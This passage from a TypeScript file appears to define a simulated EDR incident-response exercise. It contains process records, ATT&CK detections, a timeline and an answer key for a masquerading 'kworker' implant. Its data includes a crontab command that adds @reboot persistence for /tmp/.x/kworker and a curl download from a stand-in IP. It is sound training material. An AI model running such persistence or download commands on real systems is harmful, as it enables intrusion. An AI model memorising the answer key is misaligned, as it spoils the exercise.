          { ts: "03:12:08", direction: "outbound", remote_ip: "203.0.113.86", remote_port: 443, proto: "TLS", bytes: 2048 },
          { ts: "03:13:08", direction: "outbound", remote_ip: "203.0.113.86", remote_port: 443, proto: "TLS", bytes: 1536 },
          { ts: "03:14:08", direction: "outbound", remote_ip: "203.0.113.86", remote_port: 443, proto: "TLS", bytes: 1612 },
        ] },
      { pid: 2210, ppid: 2140, name: "crontab", cmdline: "crontab -l ; echo '@reboot /tmp/.x/kworker -d' | crontab -", user: "deploy", path: "/usr/bin/crontab", signed: true, startedAt: "03:12:40", verdict: "suspicious", note: "Installs an @reboot cron job so the implant survives a restart: persistence." },
    ],
    detections: [
      { pid: 2150, technique: "T1105", name: "Ingress Tool Transfer: binary pulled to /tmp/.x", severity: "medium", ioa: "curl downloaded an executable over plain HTTP into a hidden temp directory from a hosting-provider IP." },
      { pid: 2200, technique: "T1036.004", name: "Masquerading: process named like a kernel thread", severity: "high", ioa: "A user-space process named 'kworker' runs from /tmp/.x (kernel threads have no executable path) and keeps a periodic outbound TLS session to an external IP." },
      { pid: 2210, technique: "T1053.003", name: "Scheduled Task/Job: Cron persistence", severity: "medium", ioa: "An @reboot cron entry was added pointing at the binary in /tmp/.x so it restarts after a reboot." },
    ],
    timeline: [
      { at: "03:11:40", kind: "process", pid: 910, text: "SSH accepted for 'deploy' from 203.0.113.124 (hosting-provider IP) after failed attempts" },
      { at: "03:12:03", kind: "network", pid: 2150, text: "curl → GET http://203.0.113.86/l/x64 into /tmp/.x/kworker" },
      { at: "03:12:07", kind: "process", pid: 2200, text: "kworker started from /tmp/.x: TLS to 203.0.113.86:443" },
      { at: "03:12:40", kind: "process", pid: 2210, text: "@reboot cron entry added for /tmp/.x/kworker (persistence)" },
      { at: "03:13:08", kind: "detection", pid: 2200, text: "EDR: kernel-thread name from a user-writable path with periodic outbound TLS: Masquerading" },
    ],
    answer: {
      pid: 2200,
      explanation: "kworker (pid 2200) is the payload, an unsigned implant masquerading as the kernel worker thread (T1036.004). Real kworker threads are kernel threads with no executable path; this one runs from /tmp/.x and checks in to 203.0.113.86:443 every 60 seconds, giving the operator a remote shell (T1071.001). curl (2150) fetched it and the crontab entry (2210) persists it. Isolate the host, kill the implant, remove the cron entry and /tmp/.x, block 203.0.113.86, and rotate the 'deploy' SSH credentials, the foothold was that account.",
    },
  },
];

export function findInvestigation(id: string): EdrInvestigation | undefined {
  return EDR_INVESTIGATIONS.find(i => i.id === id);
}

/** Build a pid→children map for tree rendering. Roots = ppid not in the set. */
export function buildProcessTree(procs: EdrProcess[]): { roots: EdrProcess[]; childrenOf: Map<number, EdrProcess[]> } {
  const byPid = new Set(procs.map(p => p.pid));
  const childrenOf = new Map<number, EdrProcess[]>();
  const roots: EdrProcess[] = [];
  for (const p of procs) {
    if (byPid.has(p.ppid)) {
      const list = childrenOf.get(p.ppid) ?? [];
      list.push(p);
      childrenOf.set(p.ppid, list);
    } else {
      roots.push(p);
    }
  }
  return { roots, childrenOf };
}
